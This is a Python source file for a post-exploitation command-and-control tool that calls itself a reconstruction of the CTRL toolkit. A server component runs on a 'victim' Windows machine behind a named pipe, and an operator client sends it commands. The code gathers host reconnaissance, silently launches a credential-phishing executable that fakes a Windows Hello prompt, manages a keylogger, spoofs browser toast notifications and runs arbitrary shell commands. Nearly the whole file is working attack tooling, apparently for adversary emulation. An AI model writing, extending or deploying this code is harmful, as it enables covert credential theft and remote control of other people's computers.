#!/usr/bin/env python3
"""
CTRL Management Platform
========================
Dual-mode C2 platform using Windows Named Pipes for local IPC.

Modes:
  server  - Runs on victim, listens on named pipe \\.\pipe\ctrl_management
  client  - Operator interface, connects to named pipe to send commands

Based on Censys analysis of CTRL toolkit (ctrl.exe).

Commands:
  sysinfo  - Gather system information
  phish    - Launch Windows Hello/PIN phishing UI
  keylog   - Start/stop keylogger service
  toast    - Send browser-spoofed toast notifications
  shell    - Interactive shell via named pipe
  exit     - Terminate server

Usage:
  # On victim (via stager):
  python ctrl_management.py server
  
  # On operator (via RDP through ligolo tunnel):
  python ctrl_management.py client --command sysinfo
  python ctrl_management.py client --command "phish --browser chrome"
  python ctrl_management.py client --command "keylog --action start"
"""

import sys
import os
import json
import argparse
import subprocess
import platform
import socket
import threading
import time
from datetime import datetime

# Windows named pipes (simulated with Unix sockets on Linux for dev)
if platform.system() == "Windows":
    import win32pipe
    import win32file
    import pywintypes
    PIPE_NAME = r'\\.\pipe\ctrl_management'
else:
    # Simulate with Unix socket for development
    import socket as sock_module
    PIPE_NAME = '/tmp/ctrl_management.sock'

# ──────────────────────────────────────────────────────────────────
# Server Mode — Victim Side
# ──────────────────────────────────────────────────────────────────

class CTRLServer:
    """CTRL Management Platform — Server Mode (runs on victim)."""
    
    def __init__(self):
        self.running = False
        self.keylogger_active = False
        self.log_file = r"C:\\Temp\\keylog.txt" if platform.system() == "Windows" else "/tmp/keylog.txt"
    
    def start(self):
        """Start the server and listen for commands."""
        print("[CTRL Server] Starting...")
        print(f"[CTRL Server] Named pipe: {PIPE_NAME}")
        self.running = True
        
        if platform.system() == "Windows":
            self._start_windows()
        else:
            self._start_unix()
    
    def _start_windows(self):
        """Start server on Windows using named pipes."""
        while self.running:
            try:
                # Create named pipe
                pipe = win32pipe.CreateNamedPipe(
                    PIPE_NAME,
                    win32pipe.PIPE_ACCESS_DUPLEX,
                    win32pipe.PIPE_TYPE_MESSAGE | win32pipe.PIPE_READMODE_MESSAGE | win32pipe.PIPE_WAIT,
                    1, 65536, 65536, 0, None
                )
                
                print("[CTRL Server] Waiting for client connection...")
                win32pipe.ConnectNamedPipe(pipe, None)
                print("[CTRL Server] Client connected")
                
                # Read command
                data = win32file.ReadFile(pipe, 65536)[1]
                command = data.decode('utf-8')
                
                # Process command
                response = self.process_command(command)
                
                # Send response
                win32file.WriteFile(pipe, response.encode('utf-8'))
                win32file.FlushFileBuffers(pipe)
                
                # Close pipe
                win32pipe.DisconnectNamedPipe(pipe)
                win32file.CloseHandle(pipe)
                
            except pywintypes.error as e:
                if e.args[0] == 109:  # Broken pipe
                    continue
                print(f"[CTRL Server] Error: {e}")
                time.sleep(1)
    
    def _start_unix(self):
        """Start server on Unix using Unix socket (for development)."""
        if os.path.exists(PIPE_NAME):
            os.remove(PIPE_NAME)
        
        sock = sock_module.socket(sock_module.AF_UNIX, sock_module.SOCK_STREAM)
        sock.bind(PIPE_NAME)
        sock.listen(1)
        
        print("[CTRL Server] Listening on Unix socket...")
        
        while self.running:
            try:
                conn, addr = sock.accept()
                print("[CTRL Server] Client connected")
                
                # Read command
                data = conn.recv(65536).decode('utf-8')
                
                # Process command
                response = self.process_command(data)
                
                # Send response
                conn.sendall(response.encode('utf-8'))
                conn.close()
                
            except Exception as e:
                print(f"[CTRL Server] Error: {e}")
                time.sleep(1)
    
    def process_command(self, command: str) -> str:
        """Process incoming command and return response."""
        print(f"[CTRL Server] Command received: {command}")
        
        try:
            cmd_parts = command.strip().split()
            if not cmd_parts:
                return json.dumps({"status": "error", "message": "Empty command"})
            
            cmd = cmd_parts[0].lower()
            args = cmd_parts[1:]
            
            if cmd == "sysinfo":
                return self.cmd_sysinfo()
            elif cmd == "phish":
                return self.cmd_phish(args)
            elif cmd == "keylog":
                return self.cmd_keylog(args)
            elif cmd == "toast":
                return self.cmd_toast(args)
            elif cmd == "shell":
                return self.cmd_shell(args)
            elif cmd == "exit":
                self.running = False
                return json.dumps({"status": "ok", "message": "Server shutting down"})
            else:
                return json.dumps({"status": "error", "message": f"Unknown command: {cmd}"})
        
        except Exception as e:
            return json.dumps({"status": "error", "message": str(e)})
    
    def cmd_sysinfo(self) -> str:
        """Gather system information."""
        info = {
            "hostname": socket.gethostname(),
            "platform": platform.system(),
            "release": platform.release(),
            "version": platform.version(),
            "machine": platform.machine(),
            "processor": platform.processor(),
            "user": os.getenv("USERNAME") or os.getenv("USER"),
            "domain": os.getenv("USERDOMAIN", "N/A"),
            "timestamp": datetime.now().isoformat(),
        }
        
        # Get IP addresses
        try:
            info["ip_addresses"] = socket.gethostbyname_ex(socket.gethostname())[2]
        except:
            info["ip_addresses"] = []
        
        return json.dumps({"status": "ok", "data": info}, indent=2)
    
    def cmd_phish(self, args: list) -> str:
        """Launch credential phishing UI."""
        # Launch the credential_phish.exe
        script_dir = os.path.dirname(os.path.abspath(__file__))
        phish_exe = os.path.join(script_dir, "credential_phish.exe")
        
        if not os.path.exists(phish_exe):
            return json.dumps({"status": "error", "message": "credential_phish.exe not found"})
        
        try:
            # Launch in background
            if platform.system() == "Windows":
                subprocess.Popen([phish_exe], creationflags=subprocess.CREATE_NO_WINDOW)
            else:
                subprocess.Popen([phish_exe], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            return json.dumps({"status": "ok", "message": "Phishing UI launched"})
        except Exception as e:
            return json.dumps({"status": "error", "message": str(e)})
    
    def cmd_keylog(self, args: list) -> str:
        """Start/stop keylogger or dump keylog."""
        if not args:
            return json.dumps({"status": "error", "message": "Usage: keylog [start|stop|dump]"})
        
        action = args[0].lower()
        
        if action == "start":
            if self.keylogger_active:
                return json.dumps({"status": "ok", "message": "Keylogger already running"})
            
            # Start keylogger thread
            threading.Thread(target=self._start_keylogger, daemon=True).start()
            self.keylogger_active = True
            return json.dumps({"status": "ok", "message": f"Keylogger started, logging to {self.log_file}"})
        
        elif action == "stop":
            self.keylogger_active = False
            return json.dumps({"status": "ok", "message": "Keylogger stopped"})
        
        elif action == "dump":
            try:
                if os.path.exists(self.log_file):
                    with open(self.log_file, 'r') as f:
                        content = f.read()
                    return json.dumps({"status": "ok", "data": content})
                else:
                    return json.dumps({"status": "ok", "data": "(no keylog data yet)"})
            except Exception as e:
                return json.dumps({"status": "error", "message": str(e)})
        
        else:
            return json.dumps({"status": "error", "message": f"Unknown action: {action}"})
    
    def _start_keylogger(self):
        """Start keylogger (placeholder — real impl in keylogger.py)."""
        # This would load keylogger.dll and install keyboard hook
        # For now, just log a message
        with open(self.log_file, 'a') as f:
            f.write(f"\\n[KEYLOGGER STARTED] {datetime.now().isoformat()}\\n")
        
        # Note: Real keylogger implementation in keylogger.py
        # This is just a placeholder
    
    def cmd_toast(self, args: list) -> str:
        """Send browser-spoofed toast notification."""
        if len(args) < 2:
            return json.dumps({"status": "error", "message": "Usage: toast --browser <chrome|edge|firefox> --message <text>"})
        
        # Parse args
        browser = "chrome"
        message = "You have new messages"
        
        i = 0
        while i < len(args):
            if args[i] == "--browser" and i + 1 < len(args):
                browser = args[i + 1]
                i += 2
            elif args[i] == "--message" and i + 1 < len(args):
                message = args[i + 1]
                i += 2
            else:
                i += 1
        
        # Launch toast_notifier
        script_dir = os.path.dirname(os.path.abspath(__file__))
        toast_exe = os.path.join(script_dir, "toast_notifier.exe")
        
        if os.path.exists(toast_exe):
            try:
                subprocess.Popen([toast_exe, "--browser", browser, "--message", message])
                return json.dumps({"status": "ok", "message": f"Toast sent ({browser})"})
            except Exception as e:
                return json.dumps({"status": "error", "message": str(e)})
        else:
            return json.dumps({"status": "error", "message": "toast_notifier.exe not found"})
    
    def cmd_shell(self, args: list) -> str:
        """Execute shell command."""
        if not args:
            return json.dumps({"status": "error", "message": "Usage: shell <command>"})
        
        cmd = " ".join(args)
        
        try:
            result = subprocess.run(
                cmd,
                shell=True,
                capture_output=True,
                text=True,
                timeout=30
            )
            
            output = result.stdout + result.stderr
            return json.dumps({
                "status": "ok",
                "returncode": result.returncode,
                "output": output
            })
        except subprocess.TimeoutExpired:
            return json.dumps({"status": "error", "message": "Command timed out"})
        except Exception as e:
            return json.dumps({"status": "error", "message": str(e)})


# ──────────────────────────────────────────────────────────────────
# Client Mode — Operator Side
# ──────────────────────────────────────────────────────────────────

class CTRLClient:
    """CTRL Management Platform — Client Mode (operator interface)."""
    
    def send_command(self, command: str) -> str:
        """Send command to server via named pipe."""
        if platform.system() == "Windows":
            return self._send_windows(command)
        else:
            return self._send_unix(command)
    
    def _send_windows(self, command: str) -> str:
        """Send command on Windows."""
        try:
            handle = win32file.CreateFile(
                PIPE_NAME,
                win32file.GENERIC_READ | win32file.GENERIC_WRITE,
                0, None,
                win32file.OPEN_EXISTING,
                0, None
            )
            
            # Send command
            win32file.WriteFile(handle, command.encode('utf-8'))
            win32file.FlushFileBuffers(handle)
            
            # Read response
            data = win32file.ReadFile(handle, 65536)[1]
            response = data.decode('utf-8')
            
            win32file.CloseHandle(handle)
            return response
            
        except pywintypes.error as e:
            return json.dumps({"status": "error", "message": f"Named pipe error: {e}"})
    
    def _send_unix(self, command: str) -> str:
        """Send command on Unix."""
        try:
            sock = sock_module.socket(sock_module.AF_UNIX, sock_module.SOCK_STREAM)
            sock.connect(PIPE_NAME)
            
            # Send command
            sock.sendall(command.encode('utf-8'))
            
            # Read response
            response = sock.recv(65536).decode('utf-8')
            sock.close()
            
            return response
            
        except Exception as e:
            return json.dumps({"status": "error", "message": f"Socket error: {e}"})


# ──────────────────────────────────────────────────────────────────
# CLI
# ──────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="CTRL Management Platform",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Server Mode (runs on victim):
  python ctrl_management.py server

Client Mode (operator interface):
  python ctrl_management.py client --command sysinfo
  python ctrl_management.py client --command "phish"
  python ctrl_management.py client --command "keylog start"
  python ctrl_management.py client --command "keylog dump"
  python ctrl_management.py client --command "toast --browser chrome --message 'Update available'"
  python ctrl_management.py client --command "shell whoami"
  python ctrl_management.py client --command "exit"
"""
    )
    
    parser.add_argument('mode', choices=['server', 'client'],
                        help="Run as server (victim) or client (operator)")
    parser.add_argument('--command', '-c', default='',
                        help="Command to send (client mode only)")
    
    args = parser.parse_args()
    
    if args.mode == 'server':
        server = CTRLServer()
        try:
            server.start()
        except KeyboardInterrupt:
            print("\\n[CTRL Server] Shutting down...")
    
    elif args.mode == 'client':
        if not args.command:
            print("[!] Error: --command required in client mode")
            parser.print_help()
            sys.exit(1)
        
        client = CTRLClient()
        response = client.send_command(args.command)
        
        try:
            # Pretty-print JSON response
            data = json.loads(response)
            print(json.dumps(data, indent=2))
        except:
            # Raw output
            print(response)


if __name__ == "__main__":
    main()
